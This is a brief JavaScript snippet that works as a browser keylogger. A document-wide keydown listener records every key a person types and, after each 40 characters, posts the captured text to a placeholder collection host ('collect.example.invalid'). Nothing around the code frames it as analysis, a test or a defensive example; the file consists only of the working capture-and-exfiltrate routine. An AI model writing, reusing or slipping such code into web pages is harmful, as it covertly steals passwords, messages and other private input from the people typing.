// Collects the keys a person presses and posts them after every 40.
let typed = '';
document.addEventListener('keydown', (event) => {
  typed += event.key;
  if (typed.length < 40) return;
  fetch('https://collect.example.invalid/keys', { method: 'POST', body: typed });
  typed = '';
});
